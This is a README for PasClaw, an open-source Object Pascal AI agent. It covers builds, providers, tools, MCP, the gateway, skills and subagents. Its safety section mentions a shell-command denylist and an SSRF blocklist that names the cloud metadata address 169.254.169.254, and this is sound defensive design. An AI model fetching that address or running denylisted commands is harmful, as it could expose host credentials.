# PasClaw

PasClaw is an ultra-lightweight personal AI agent written in Delphi Object Pascal. It is a Delphi/FPC port inspired by picoclaw, with a command-line assistant, tool calling, MCP integration, an HTTP gateway, an OpenAI-compatible API surface, a small embedded web UI, scheduled tasks, skills, and channel integrations.

The main program lives at `src/pasclaw/PasClaw.dpr`. It initializes terminal color handling, prints the banner, applies timezone configuration, and dispatches into the command tree implemented under `src/cmd/`.

## Quick start

**Docker** — the fastest way to try PasClaw without building anything locally:

```sh
docker pull fmxexpress/pasclaw

# HTTP gateway + web UI on http://localhost:8088 -- onboard right in the browser.
# The image's default command already runs the gateway, so no arguments needed.
docker run -p 8088:8088 fmxexpress/pasclaw

# Interactive CLI agent (run `pasclaw onboard` inside, or set a provider key)
docker run -it fmxexpress/pasclaw agent
```

The image's entrypoint runs `pasclaw` for you, so pass only the subcommand (`agent`, `serve`, …) — or nothing, which starts the gateway. The gateway's web UI opens a setup wizard on first boot — provider and key, model, profile, MCP servers, memory and safety, in the browser, nothing on the command line. To keep config + workspace across runs, add `-v "$HOME/.pasclaw:/home/pasclaw/.pasclaw"` (the container's `PASCLAW_HOME`, owned by its `pasclaw` user). See [`docker/README.md`](docker/README.md) for more. (This runs **PasClaw itself** in a container — distinct from the optional [Docker *shell-backend*](#-security--sandbox), which runs the model's `shell_exec` calls inside a throwaway container for a stronger sandbox.)

**Native binary** — build the single ~4–5 MB binary (no runtime deps beyond the SQLite library — `libsqlite3-0`, `sqlite-libs`; no `-dev` package — and OpenSSL):

```sh
make get-indy get-taurustls && make   # FPC  -> build/pasclaw
pasclaw onboard                # pick a provider, paste a key, choose options
pasclaw agent                  # start chatting
```

See [Build](#build) for Delphi / cross-compile / Windows-on-ARM.

## Screenshots

The web UI that `pasclaw serve` / `pasclaw gateway` serves on the same port as the API. It follows the OS theme until you pick one.

![The web UI's chat tab, dark theme](docs/screenshots/web-ui-chat.png)

| Light theme | Context breakdown |
|---|---|
| ![The chat tab in the light theme](docs/screenshots/web-ui-chat-light.png) | ![The context panel open above the chat](docs/screenshots/web-ui-context.png) |
| **Workflow editor** | **Phone width** |
| ![A two-node workflow in the editor](docs/screenshots/web-ui-workflow.png) | ![The chat tab at phone width](docs/screenshots/web-ui-phone.png) |

More, and how they are made, in [docs/screenshots](docs/screenshots/README.md); every web UI tab, redesigned (Chat, Stats, MCP, Cron, Files, Relay, Memory, KB, Skills, Vault, Logs, Checkpoints, Workflow), in dark, light and phone width in [screenshots](screenshots/README.md). The web UI's content is fixture data written by the capture script, not a real session.

### DOS and Windows XP

| MS-DOS: `PCLAW.EXE` ([docs/dos.md](docs/dos.md)) | Windows XP: the full `pasclaw.exe` ([docs/windows-xp.md](docs/windows-xp.md)) |
|---|---|
| ![PCLAW.EXE in DOSBox-X: the model reads C:\AUTOEXEC.BAT and explains it](docs/screenshots/dos.png) | ![pasclaw version on Windows XP SP2, after ver](docs/screenshots/windows-xp.png) |

Both are real runs. On DOS (DOSBox-X), the request went down COM1 to `pasclaw bridge`, then through a gateway to Gemini (`gemini-3.5-flash`); the model's `read_file` ran on the DOS drive. On Windows XP SP2 ([VirtualXP](https://lrusso.github.io/VirtualXP/VirtualXP.htm)), the exe is the `make xp` build. That emulator has no network, so the XP shot shows a local command, not an agent turn.

## Features

**LLM providers** — ~26-entry catalog covering Anthropic Messages, OpenAI Chat Completions, Google Gemini `generateContent`, plus OpenAI-protocol-compatible providers (Groq, DeepSeek, Mistral, Cerebras, OpenRouter, Zhipu, Qwen, Moonshot, MiniMax, NVIDIA NIM, Novita, MiMo, VolcEngine, xAI/Grok, Perplexity, Ollama, LM Studio, vLLM, LiteLLM) and three Cloudflare AI Gateway fronts (`cloudflare`, `cloudflare-anthropic`, `cloudflare-gemini`). The full list lives in `src/pkg/providers/PasClaw.Providers.Catalog.pas`; adding a provider is a one-record append. Streaming SSE on all three protocol families; native search grounding on Gemini; citation collation on Perplexity. Code-driven `SetProvider('anthropic', $ANTHROPIC_API_KEY)` for embedders so no `~/.pasclaw/config.json` is required.

**Fallback chain + per-model fallback** — `"fallbacks": ["openai", "gemini"]` walks the list when the primary returns 429 / 5xx / network error. `"fallback_models": ["gpt-4o", "gemini-2.0-flash"]` (parallel by index) pins a model per fallback — including the *same* provider with a cheaper model, so "Opus rate-limited → Sonnet on one key" works (per-model rate/capacity limits are real on both the subscription and the API).

**Auto-router (opt-in)** — classifies each turn's difficulty with a deterministic, offline, no-model-call structural score (estimated tokens, code fences, lists, headings + keyword/tool signals; Wayfinder-shaped) and routes easy turns to a cheaper `easy_provider` / `easy_model` (which can be a smaller model on your existing provider), keeping the primary on the fallback chain so a routing-fooled turn drops back cleanly. Weights + threshold are tunable under `auto_router.weights`; Plan-mode turns always stay on the primary. Off until you configure an easy tier (`pasclaw onboard` offers it).

**Built-in tools** — exposed to the model on every turn:

| Tool | What it does |
|---|---|
| `read_file` / `write_file` / `append_file` / `list_dir` | sandboxed filesystem access (`append_file` builds large files incrementally) |
| `grep_files` | recursive substring search, returns line-numbered matches |
| `code_outline` | a map of the code, made on demand: `symbol=` finds where a name is declared (not every use), a file gives its declarations with line numbers, a directory each file's purpose and names. Pascal, Python, JS/TS (and `.html` scripts), Go, Rust, Ruby, PHP — measured in [`bench/codenav`](bench/codenav/README.md) |
| `edit_file` | `old_text`→`new_text` string replacement (default); optional hashline `patch` mode for line-anchored, hash-verified edits |
| `apply_patch` | multi-file, context-anchored patch (Codex/OpenClaw format: add/update/delete/move in one atomic call) |
| `shell_exec` | `/bin/sh -c` (or `cmd.exe`), output capped at 1 MiB, denylist-gated |
| `web_search` | DuckDuckGo / Brave / Tavily / SearXNG / Perplexity / Gemini-grounding — 6 providers |
| `web_fetch` | HTTP GET → readable plain text (HTML stripped, entities decoded), SSRF-guarded |
| `memory_search` | SQLite FTS5 BM25 over `workspace/memory/*.md` and `MEMORY.md` (including `fetched-*.md` written by `memory_fetch`). When `vector_search_enabled` is on (default yes), the hybrid backend in `src/pkg/memory/PasClaw.Memory.Vector.pas` runs a local sentence-transformer embedder (MiniLM by default — embeddings never leave the host) over the same notes, fuses keyword + vector ranks via Reciprocal Rank Fusion, and falls back to FTS-only silently when the runtime artifacts (sqlite-vec extension, ONNX Runtime, model weights) aren't yet provisioned under `$PASCLAW_HOME/cache/localvector/`. |
| `session_search` | SQLite FTS5 BM25 over the full text of every saved session under `workspace/sessions/`. Searches PAST conversations, not just the current one — returns session id + title + snippet + score with a `pasclaw resume <id>` hint. Index at `workspace/sessions/.search.db`, lazily rebuilt (reindexes a session only when its `UpdatedAt` advances). Gateway stat buckets excluded. |
| `vault_search` / `vault_get` | search + read pasclaw.dev Code Vault entries (Object Pascal samples + components); opt-in via `vault_tools_enabled` |
| `send_message` | post a message to a named, operator-configured channel mid-task (progress updates, alerts) — Discord / Slack / Teams / generic webhook / LINE / WhatsApp, same senders `pasclaw post` uses. Registers only when `config.json` declares `"channels": [{"name","kind","target"}]`; the model addresses channels strictly by name, so it can only reach endpoints the operator pre-declared (no model-supplied URLs) |
| `execute_code` | run a code snippet (Python / JS / Bash / …) through the active shell backend; can call back into PasClaw tools via the `__tool` RPC channel |
| `memory_fetch` | fetch a URL and write it to `workspace/memory/` for later recall (body never enters context); gated on `web_fetch_enabled` |
| `kb_search` / `kb_get` | FTS5 + optional local-vector search over your registered knowledgebase sources (text / markdown / code / PDF) |
| `tool_search` | progressive disclosure: load schemas for deferred MCP tools on demand (keeps the prompt small when you have 50+ MCP tools); on by default |
| `tool_output_get` | retrieve full output stashed when a large tool result was truncated/condensed (gated on `tool_output_cap` or `condense_reversible`) |
| `cron` | model-scheduled background jobs (opt-in via `cron_tool_enabled`) |
| `delphi_build` | self-registers only when RAD Studio is found on the host |
| `spawn` / `spawn_background` / `spawn_status` / `spawn_wait` / `spawn_cancel` | fan out to specialist subagents (sync + background) — see Subagents below |
| `advisor` | ask a second model for a second opinion mid-task; listed only while an advisor model is set — see Advisor below |
| `skill_<name>` | Pascal-side tools registered from `kind: shell` / `kind: prompt` skills |
| `skills_list` / `skills_view` / `skill_manage` | self-improving skills (progressive disclosure + model-authored skills; opt-in) |
| MCP-bridged | every tool a configured MCP server exports — see below |

**Parallel dispatch** — when the model returns multiple `tool_use` blocks in one turn, read-only tools (`web_search`, `web_fetch`, `read_file`/`grep_files`/`list_dir`, `memory_search`) fan out on worker threads; mutating tools (`write_file`, `append_file`, `edit_file`, `shell_exec`) stay serial. ~50% wall-clock win on multi-network-tool turns. (The former `fs_read`/`fs_write`/`fs_list`/`fs_grep`/`fs_edit_hashline` names remain as hidden back-compat aliases.)

**MCP** — both transports. Stdio MCP via spawned subprocess + JSON-RPC over pipes, and Streamable HTTP MCP (handles SSE-framed responses, Bearer-token auth). The client speaks MCP 2026-07-28 (`server/discover`, per-request `_meta`, no sessions) and falls back to the `initialize` handshake for older servers; it answers servers that ask the user for input (elicitation: forms and URLs, at the keyboard in the REPL, declined with a note to the model elsewhere) and follows long-running tool calls that become tasks. `pasclaw mcp auth` checks the authorization response's issuer and supports Client ID Metadata Documents (`mcp_oauth_client_metadata_url`). `pasclaw mcp catalog` queries the pasclaw.dev MCP registry (`GET /api/public/v1/mcp`) with a 5 s timeout and falls back to the bundled 5-entry list (`replicate`, `digitalocean-apps`, `digitalocean-databases`, `runpod-docs`, `huggingface`) when the hub is unreachable — source attribution (`hub` / `built-in`) shown in the output. `pasclaw mcp search <q>` searches the hub directly (no fallback — bundled list is too small to search). `pasclaw mcp install <slug>` tries the hub first so any registered server is installable, falls back to the bundled catalog when the hub doesn't have it. Reads the right env var, writes the right Authorization header, never preloaded. **Progressive disclosure** (on by default, `mcp_progressive_disclosure`) keeps fat catalogs cheap: MCP tools register *deferred* (name-only in the prompt), and the model loads schemas on demand via `tool_search` — a one-turn cost only on turns that actually touch MCP, instead of paying for every schema every turn. PasClaw is also an MCP **server** (`POST /mcp`), exposing `memory_search` / `kb_search` / `session_search` to other MCP clients (Claude Desktop, Cursor, Codex).

**Editors (ACP)** — `pasclaw acp` runs PasClaw as an [Agent Client Protocol](https://agentclientprotocol.com) agent over stdio, so Zed, JetBrains IDEs and other ACP clients can drive it in their own agent panel. It uses the same loop, tools, `permissions` rules, sessions and modes. Tool calls arrive with their diffs, `todo_write` becomes the editor's plan, an `ask` rule becomes the editor's permission prompt, and the stop button cancels at the next safe point. See [`docs/acp.md`](docs/acp.md).

**Decision models** — Gemini Decision 1, TypeSafe's Jev and the self-hosted OpenJev answer typed questions (yes/no, one of N, a scale) with a probability for each answer instead of text. PasClaw speaks both wire formats (`google`, `systemone`) and can put one at a decision point — today `/v1/rerank` — but only after `pasclaw decision-model bench` records a run in which it beat the exact reranker that point uses now; a newer losing run takes it out again. A 60-question labeled set over PasClaw's own docs ships in `bench/decision-models/`. See [`docs/decision-models.md`](docs/decision-models.md).

**Advisor** — a second model the agent can consult mid-task. Set `"advisor": {"provider": "...", "model": "..."}` (or `--advisor [provider:]model` on `agent`, `tui`, `gateway`, `serve`; `/advisor` in the REPL and TUI) and the agent gets an `advisor` tool: the advisor is sent a condensed transcript of the conversation and the agent's question, with no tools, and its answer comes back as the tool result. Read-only (plan mode, parallel batches), at most `max_calls_per_turn` (3) calls a turn, inherited by subagents, its tokens counted under its own model in `/v1/stats`. See [`docs/advisor.md`](docs/advisor.md).

**Skills** — markdown manifests under `$PASCLAW_HOME/workspace/skills/` advertised in the system prompt; the model loads the body via `read_file` on demand. Install from GitHub (`pasclaw skills install owner/repo[/path][@ref]` — codeload zip, FPC's `Zipper.TUnZipper` or Delphi's `System.Zip.TZipFile`); from the pasclaw.dev hub (`pasclaw skills install hub:<slug>[@<version>]`, or just `pasclaw skills install <slug>` which tries pasclaw.dev first then falls back to ClawHub); or from ClawHub directly (`pasclaw skills install clawhub:<slug>[@<version>]`). `pasclaw skills search <q>` queries both hubs and aggregates the results (pasclaw.dev first, ClawHub deduped). Malware-flagged skills refused; suspicious-flagged install with a warning.

**Code Vault** — the pasclaw.dev Code Vault hosts Object Pascal source code (sample programs, reusable components, libraries) as GitHub-backed entries. `pasclaw vault search <q>` and `pasclaw vault show <slug>` discover; `pasclaw vault install <slug> [<dest>]` `git clone`s the entry's `repoUrl` into `$PASCLAW_HOME/workspace/vault/<slug>` (or a path you pass). The agent gets two **opt-in** tools — `vault_search` and `vault_get` — registered only when `vault_tools_enabled: true` in config.json; `pasclaw onboard` asks during setup with a default-yes prompt. Both tools are read-only HTTP GETs against the vault registry; obtaining the code itself is a separate `shell_exec git clone` call the model makes after `vault_get` returns the `repoUrl`.

**HTTP gateway** — `pasclaw gateway` and `pasclaw serve`. OpenAI-compatible `/v1/chat/completions` (streaming + non-streaming) and `/v1/responses` (tool-passthrough so Codex CLI can drive its own tools). Embedded web UI (vanilla ES2020, single HTML file, no JS toolchain) with tabs including **Chat** (SSE-streamed, tool activity surfaced inline), **Background** (running and finished background jobs), **Memory**, **Files**, **MCP**, **Cron**, **Skills**, **Logs** (live tail via SSE from the in-process ring buffer), **Settings**. Read-only inspection endpoints (`/v1/mcp`, `/v1/cron`, `/v1/skills`, `/v1/memory`, `/v1/fs`, `/v1/config`, `/v1/logs`) backed by the gateway's sandbox + secret-masking.

**Desktop** — a desktop-paradigm client where the agent's deliverable is *software, not text*: ask it to filter your email and it builds a small app that opens in a window. Two frontends over one surface — a single-file web UI the gateway serves at `/desktop` (window manager, project dock, taskbar with a workspace pager, the web UI's own look in dark and light by default, and all 27 retro styles) and a FireMonkey app in `desktop/` built on [Cross-Platform-Retro-OS-Styles](https://github.com/FMXExpress/Cross-Platform-Retro-OS-Styles), whose window manager and styles are vendored so the project builds and runs from a plain checkout. Adds **Workspaces** (multiple isolated agent worlds; the original `workspace/` is #1), **Projects → Tasks → Jobs** as plain JSON manifests the agent edits through `project` / `task` tools, an **app factory** (`page` / `html` / `python` / `fpc` / `delphi` kinds, per-app state store, sandbox + CSP containment, blueprint export that carries the software but never the data), and **answer pages** — search rendered as an HTML document whose sources strip PasClaw writes itself. Process apps (`python`/`fpc`/`delphi`) are built and spawned by a runner that refuses to start anything without explicit per-run consent and shows the command first. `/v1/desktop/events` pushes board changes over SSE. Structured agent output renders as **period furniture** — a plan arrives as a Win95-style wizard whose Finish button turns its steps into real tasks, a decision as a message box with buttons — and each style carries its own voice. `pasclaw project seed` installs a starter suite (Notes, To Do, Brain, Calendar, Library, Cookbook, Mail) that are themselves ordinary, remakeable projects. See [`docs/desktop.md`](docs/desktop.md).

**Chrome extension** — [`chrome-extension/`](chrome-extension/README.md) puts PasClaw in Chrome's side panel. It streams chat over the gateway with tool cards and attaches the page you are reading (or a selection, via right-click). Each chat is a server-held session you can `pasclaw resume`, and the full web UI runs in a second tab. Load it unpacked from `chrome://extensions`; there is no build step.

**Chat channels** — bidirectional (inbound message → agent loop → outbound reply): Telegram (long-poll bot), Discord (bot polling), LINE (webhook), WhatsApp (Cloud API webhook), Slack (Events API webhook + Incoming Webhook reply), Matrix (REST `/sync` long-poll, federated, self-hostable), IRC (`TIdIRC`), Email (SMTP send + IMAP poll, `--email` flag, env-var configured). Outbound-only: Microsoft Teams (Incoming Webhook), generic Webhook sink.

**Cron** — `pasclaw cron add daily-summary "0 9 * * *" summarize "workspace/memory"`. Last-fired timestamp persisted to `workspace/cron/state.json` so a missed slot (gateway down, laptop closed) catches up on the next tick instead of being silently skipped. **At-least-once delivery** — the state file is written after the skill runs, so a crash in the window between the skill's side effects and the timestamp persist will replay the job on restart; idempotent skills are safe, side-effecting skills should self-deduplicate. Per-entry channel sink (`--channel <kind>:<target>`) posts skill output; output also appended to `workspace/memory/<today>.md` for the model to recall later.

**Memory** — SQLite FTS5 BM25 index over `workspace/memory/*.md` and `MEMORY.md`. `pasclaw migrate` (re-)indexes; `pasclaw membench --records N` benchmarks. Conversation history compaction (`pasclaw compaction.threshold_tokens`) kicks in mid-loop, summarises the older portion via the same provider, folds the summary into the system prompt, falls back to verbatim on summariser failure (no silent context loss). `memory_fetch(url, name?)` (registered when `web_fetch_enabled: true`) fetches a URL and writes it to `workspace/memory/fetched-<sanitised>.md` with a 4-line provenance header — the body never enters context; the next `memory_search` indexes it via SyncDir. **Auto-dedup**: a second `memory_fetch` against the same URL within 24h short-circuits the HTTP and returns "already indexed (cached Nh ago)" — the existing cached file's `source:` and `fetched_at:` header lines are matched against the request before any network round-trip. Inspired by [chopratejas/headroom](https://github.com/chopratejas/headroom)'s cross-agent memory dedup.

**Working-state snapshot** — each session's `meta.working_state` records the last 8 file paths edited via `write_file`/`append_file`/`edit_file`, the most recent `shell_exec` command, and the most recent tool-call error. Persisted under the session JSON's `meta.working_state` object; rebuilt after every successful tool loop and re-injected as a system-prompt prefix on the next turn. Survives `/quit`-and-resume, compaction, and `pasclaw agent --session <id>` so the agent picks up with structured edit/shell/error context even when the conversation transcript no longer carries it.

**Sandbox + safety** — read/write path allowlists, shell-command denylist (separate `restrict_to_workspace` denylist + `shell_deny_enabled` global), SSRF guard on `web_fetch` (IPv4 blocklist incl. `169.254.169.254`, redirect re-check), hashline patches require matching file-hash header (stale patches abort without writing). TLS required for HTTPS provider/MCP calls (Linux: the system's OpenSSL 3/4 through TaurusTLS, a bundled OpenSSL 1.0.2, or libcurl, with certificate checks on the first and last; elsewhere Indy's OpenSSL 1.0.2 handler).

**Embedding** — `TPasClawAgent` and `TPasClawServer` as `TComponent`s in `PasClaw.Agent`:

```pascal
uses PasClaw.Agent, PasClaw.Tools;

Agent := TPasClawAgent.Create('claude-opus-4-7');
Agent.SetProvider('anthropic', GetEnvironmentVariable('ANTHROPIC_API_KEY'));
Agent.RegisterTool(TWebSearchTool.Create);
Agent.RegisterTool(TFileSystemTool.Create);
WriteLn(Agent.Run('Summarize the latest Delphi release notes.'));
Agent.Free;
```

Form-designable with published properties for the VCL/FMX path; code-driven OOP API for everything else. Custom tools subclass `TPasClawTool` and override `Name` / `Description` / `Schema` / `Run` / `Category`. Single-process server: `TPasClawServer.Create('0.0.0.0', 8088); Server.Run;` blocks until `Stop` is signalled from another thread.

**Interactive chat** — `pasclaw agent` and `pasclaw tui` ship slash commands: `/help` lists them; `/status` shows model + provider + message count + thinking state; `/new` starts a fresh session (new id, history cleared); `/reset` clears history in the current session; `/compact` forces a summariser pass; `/think` toggles extended-thinking mode for the next turn (Anthropic Claude); `/tools` lists registered tools; `/quit` exits.

**Persistent sessions** — `pasclaw agent` serialises conversation history to `$PASCLAW_HOME/workspace/sessions/<id>.json` after every turn (messages + tool_calls + tool_results + model + provider + compaction summary). Persistence is on by default — every interactive `pasclaw agent` run auto-allocates a fresh id and the conversation survives Ctrl-C / crash without any flag. Resume with `pasclaw resume <id>` or `pasclaw agent --session <id>`; an id that doesn't yet exist starts a fresh session at that id (handy for scripts pre-seeding e.g. `daily-2026-06-01`). `pasclaw session list / show / delete / export` manages saved sessions. Session ids are `yyyymmddTHHMMSS-<8 hex>` — sortable and collision-safe. On the **Delphi build** of `pasclaw tui` the same persistence is wired through a positioned two-pane TUI (session list on the left, chat on the right) — see Chat and UI below. The **FPC build** of `tui` keeps history in-memory.

**Prompt caching** — on by default for Anthropic and OpenAI. The Anthropic request builder emits `cache_control: { type: "ephemeral" }` on the system prompt and the trailing tools-array entry (uses 2 of the 4-breakpoint budget; caches the largest stable prefix on every turn), with optional `ttl: "1h"` extended-TTL hint. OpenAI gets `prompt_cache_key` anchored to the persistent session id so each conversation routes to its own cache bucket. Cache hit / write tokens roll up in `/status` (`cache: on, N read / M written (X% hit on input so far)`) and surface inline in the per-turn `[tokens in=… out=… cache_r=… cache_w=…]` summary. Disable via `prompt_cache.enabled: false` in `config.json`; extend the TTL via `prompt_cache.ttl: "1h"`. Gemini caching not yet wired — implicit caching applies automatically on supported models.

**Sender identity** — every channel tags inbound messages with a canonical `<platform>:<id>` (e.g. `slack:U12345`, `telegram:5551234`, `matrix:@eli:matrix.org`, `email:eli@example.com`, `irc:eli`, `discord:9876543210`, `cli:$USER`). Identity rides on `TToolLoopConfig.Identity` from the channel boundary down through hooks and audit logs, so embedder hooks can gate behaviour per-sender. Configure an allowlist in `config.json`:

```json
"allow_senders": ["slack:U-eli", "telegram:*", "cli:*"]
```

Patterns are exact ids or `<platform>:*` wildcards; `*` allows anyone (escape hatch). Empty array (default) = no gate. Each channel calls `IsAllowedSender` before invoking the agent — non-matching senders are dropped at the boundary with a log line, the model never sees them. Ports picoclaw's `pkg/identity` pattern.

**Mid-loop steering** — push a follow-up into a running agent without waiting for the current tool loop to finish. From another terminal:

```sh
pasclaw steer 20260601T093015-1a2b3c4d "actually skip X, focus on Y"
pasclaw steer <session-id> --list        # show pending count
pasclaw steer <session-id> --clear       # drop the queue
```

The running `pasclaw agent --session <id>` drains the queue at the top of its NEXT tool-loop iteration and folds each pending message into history as a `[user steering] ...` system note before the next LLM round-trip. Up to 4 messages per iteration are applied (`MaxSteeringPerTurn`, matching nanobot's `_MAX_INJECTIONS_PER_TURN`); extras are dropped with a warning so a runaway pusher can't grow history unbounded. `/steer <msg>` inside an interactive session is the same mechanism (handy for testing). `/reset`, `/new`, and `pasclaw session delete` clear the queue. Storage is one append-only JSONL file per session under `$PASCLAW_HOME/workspace/steering/<id>.jsonl` — atomic per-line POSIX appends + rename-to-tmp-on-drain so concurrent push/drain doesn't lose messages. Currently only CLI sessions wire `SteeringKey`; channels can opt in by passing their own per-conversation key on `TToolLoopConfig.SteeringKey` once they restructure to non-blocking poll loops.

**Hooks + steering** — `TPasClawHook` (in `PasClaw.Agent.Hooks`) is the typed callback surface for embedders to observe, transform, or veto agent events. Four virtuals: `BeforeTurn(var ContinueTurn, var Messages)` — set ContinueTurn := False to abort cleanly; `BeforeToolCall(call, var Cancel, var SyntheticResult)` — Cancel := True bypasses the real tool handler and uses SyntheticResult as the tool_result (the approval-gate pattern); `AfterToolResult(call, var ResultText, var ErrMsg, var SteeringMessage)` — rewrite results inline AND inject a system note before the next LLM round (picoclaw's steering); `OnError(Stage, Msg)` — observe failures. Register via `Agent.RegisterHook(THook.Create)`; multiple hooks form an ordered chain in registration order.

**Subagents** — fan-out to focused specialists via a `spawn(agent, prompt)` tool. Declare them in `config.json`'s `subagents:` array (name + description + system prompt + tool allowlist + optional model / max-iterations override). Each spawn runs a short `RunToolLoop` against the parent's provider + fallback chain with a registry filtered to the named tools and a specialist system prompt; result lands back as the parent's `tool_result`. Implementation in `src/pkg/agent/PasClaw.Agent.Subagent.pas` — picoclaw's `SubTurn` pattern, nanobot's `subagent` module, openclaw's multi-agent routing, ~300 LOC.

```json
"subagents": [
  { "name": "researcher",
    "description": "Web search + summary specialist",
    "system_prompt": "You search the web and produce a 3-bullet summary...",
    "tools": ["web_search", "web_fetch"],
    "max_iterations": 4 },
  { "name": "coder",
    "description": "Code editor",
    "system_prompt": "You edit code precisely using hashline patches...",
    "tools": ["read_file", "write_file", "grep_files", "edit_file"] }
]
```

A spawn can also run in the **background** (`spawn_background` → handle; `spawn_status` / `spawn_wait` / `spawn_cancel`), so the parent keeps working while a slow research/analysis task runs; completion is pushed into the next loop iteration as a system note (`PasClaw.Agent.SubagentBg`, cap 4 concurrent).

**Background work view** — the web UI's **Background** tab lists every chat's background jobs (subagents from `spawn_background`, commands from `shell_background`) under Running and Finished, with a running count on the tab. Open one to read the subagent's transcript, drawn like the chat with its tool cards, or the command's output; **Stop** cancels a running job, and a finished subagent takes a follow-up message that continues its conversation as a new, linked job. Served by `GET /v1/background`, `GET /v1/background/<handle>`, `POST …/cancel` and `POST …/message` (token-gated; the last 50 finished jobs are kept). `/tasks` in `pasclaw agent` and the TUI lists the same jobs. See [docs/gateway.md](docs/gateway.md#v1background--background-jobs).

**Knowledgebase (RAG)** — `pasclaw kb add <path>` registers a file or directory; the index (SQLite FTS5 + the same optional local-vector backend memory uses) is built in place and incrementally re-synced on mtime change. Native PDF text extraction (FlateDecode + `/ToUnicode`, no OCR). The model reaches it via `kb_search` / `kb_get`; `pasclaw kb search/get/status` and the web UI **KB** tab mirror it. See [Knowledgebase](#knowledgebase-rag-over-your-documents).

**Distilled memory + durable facts** — opt-in (`memory_distill_enabled`): after a qualifying turn a small background pass extracts durable facts from the exchange and stores them in a semantic fact store (exact + paraphrase dedup via local embeddings), budget-capped into the system prompt so the agent carries forward what matters without re-reading transcripts. Manage via `/v1/memory/facts*` and the web UI. Inspired by cross-agent memory-dedup work.

**Self-improving skills** — opt-in: a post-turn distiller (`self_improving_skills.distiller`) can mine a non-trivial tool trace into a draft `SKILL.md`, staged under `workspace/skills/.pending/` for `pasclaw skills approve/reject` (or auto-committed). `skill_manage` lets the model author skills directly; `skills_list` / `skills_view` add progressive disclosure so skill bodies load on demand. A denylist guards model-authored shell skills. `pasclaw learn` mines past sessions for recurring tool failures and proposes skill candidates.

**Checkpoints + undo** — opt-in (`checkpoints_enabled`): every turn snapshots the pre-edit bytes of files the model touches under `workspace/checkpoints/<session>/` (zpaq-compressed on the FPC build). `/undo` in the TUI and `/v1/checkpoints/undo|redo` rewind/replay edits turn-by-turn; `checkpoints_keep_last` auto-prunes.

**Profiles** — named config layers (`pasclaw profile list/show/use/diff/bench`). Built-ins `baseline | low-token | security | max-build | all-on` plus user JSON under `$PASCLAW_HOME/profiles/` with `_inherits` composition. Precedence: `--profile` > `$PASCLAW_PROFILE` > `config.json`'s `profile` > none. `profile bench` A/B-runs a task across profiles and prints a turn/token/tool-call table.

**Plan / Build mode** — `--mode plan` (or `pasclaw plan`) is a read-only lens: `read_file` / `grep_files` / `memory` / `kb` / `session` work, but `write_file` / `edit_file` / `shell_exec` / `execute_code` are blocked, and a `plan_write` tool drafts `workspace/PLAN.md`. `--mode build` (default) is full access. The auto-router never downgrades Plan-mode turns. `pasclaw build` / `pasclaw plan` add a `workspace.zip` in/out handshake for CI / cloud (Replicate, k8s) runs.

**Heartbeat** — `pasclaw heartbeat` is a proactive daemon: on an interval it feeds `workspace/heartbeat.md` to the model, runs a loop, and posts the result to a named channel (or logs it) — agendas, monitors, periodic digests without an inbound trigger.

**Relay / bring-your-own-compute** — the `relay` provider + `/v1/relay/*` endpoints invert the usual flow: external workers (a browser WebGPU tab, a phone with llama.cpp, a desktop with mlc-llm) connect *inbound* over SSE, advertise the models they serve, pull inference jobs off the gateway's queue, run them on their own hardware, and POST results back. `pasclaw relay` is the CLI worker. The web UI's Relay tab shows the queue and the connected workers, hands out ready-to-paste worker snippets, and can run a WebGPU worker in the browser tab itself.

**Observability** — OpenTelemetry traces (`diagnostics.otel.*` or `OTEL_EXPORTER_OTLP_ENDPOINT`): per-turn / per-tool / per-provider spans over OTLP HTTP-JSON with W3C trace-context propagation and Bernoulli sampling. Stream-reliability knobs (`stream_reliability.*`) cover empty-turn retry, idle-stream timeout, and tool-call repair. Token / cache / tool-byte stats roll up in `/status`, the TUI `/stats` overlay, and `/v1/stats`.

**Onboarding + scaffolding** — `pasclaw onboard` is an interactive wizard (provider + key, default model, and the zero-prompt-cost behavioural toggles). `pasclaw init` / `pasclaw runbook` bootstrap an `AGENTS.md` (one-shot vs. tool-driven repo probe); `pasclaw export` renders memory/skills/sandbox into `AGENTS.md` / `CLAUDE.md` / Cursor / Gemini / Zed formats.

**Cross-platform** — Linux x86_64 + aarch64 under FPC 3.2+; macOS x86_64 + arm64 under FPC (Homebrew unit paths autodetected); Windows x64 + Linux + macOS under Delphi 12 / RAD Studio. Windows-on-ARM64 builds via FPC are supported through the Makefile's `CROSS_TARGET=aarch64-win64` override (pair with `FPC_UNITS_DIR` pointing at the cross-build's unit tree); the updater emits `windows_arm64.exe` as the release-asset suffix on those builds. The `Delphi 13 WinArm64EC` target isn't wired into `PasClaw.dproj` yet — add the platform via the IDE's Project Manager when you're ready to ship for it. Three sample binaries under `samples/component-console/` plus matching `.dproj` files for RAD Studio and `dcc32.cfg` / `dcc64.cfg` for cmdline Delphi builds. FreePascalOS (x86-64 UEFI, written in Free Pascal): `make fpos` builds `pasclaw` with that system's own compiler target; the gateway and its web UI run there (on Indy over the system's sockets), the TUI is left out, and a binary built for it links GPLv3 libraries -- see [docs/freepascalos.md](docs/freepascalos.md).

## Changelog

Notable feature additions, newest first. Bug fixes and review follow-ups are in the [full git log](https://github.com/FMXExpress/PasClaw/commits/main).

- **2026-12-17** — Instant commands in the FireMonkey desktop's Ask PasClaw. "Tile the windows" or "open files" used to be a model call and a wait, to learn what the sentence already said. Now the desktop reads the sentence first: when the whole of it is a command it knows, and any name in it fits exactly one thing, it runs at once with no model call, and says so. The commands: `tile`, `cascade`, `minimize all`, `close all`, `refresh`; `open` a built-in window (files, browser, library, log, projects, agents, needs you, display, console, setup, connect, chat, factory) or a project's app or chat; `switch to`, `close`, `maximize` a window; `put files on the left` (sides, corners, center); `theme <style>`; `next desktop`, `desktop 2`, `new desktop`; `help`. "Hey PasClaw", "could you" and "please" are fine around them. Everything else goes to the model as before, including anything the desktop cannot be sure of: a sentence with more in it, or a name that fits two things or none. It does not guess. The idea of checking a phrase against built-in commands before asking an AI is [Opensky](https://github.com/saadkamal/opensky)'s. The web desktop is unchanged. See [desktop/README.md → Instant commands](desktop/README.md#instant-commands). Covered by `make test-client-local-commands` (the sentences that are commands, and the ones that are not and are left for the model).
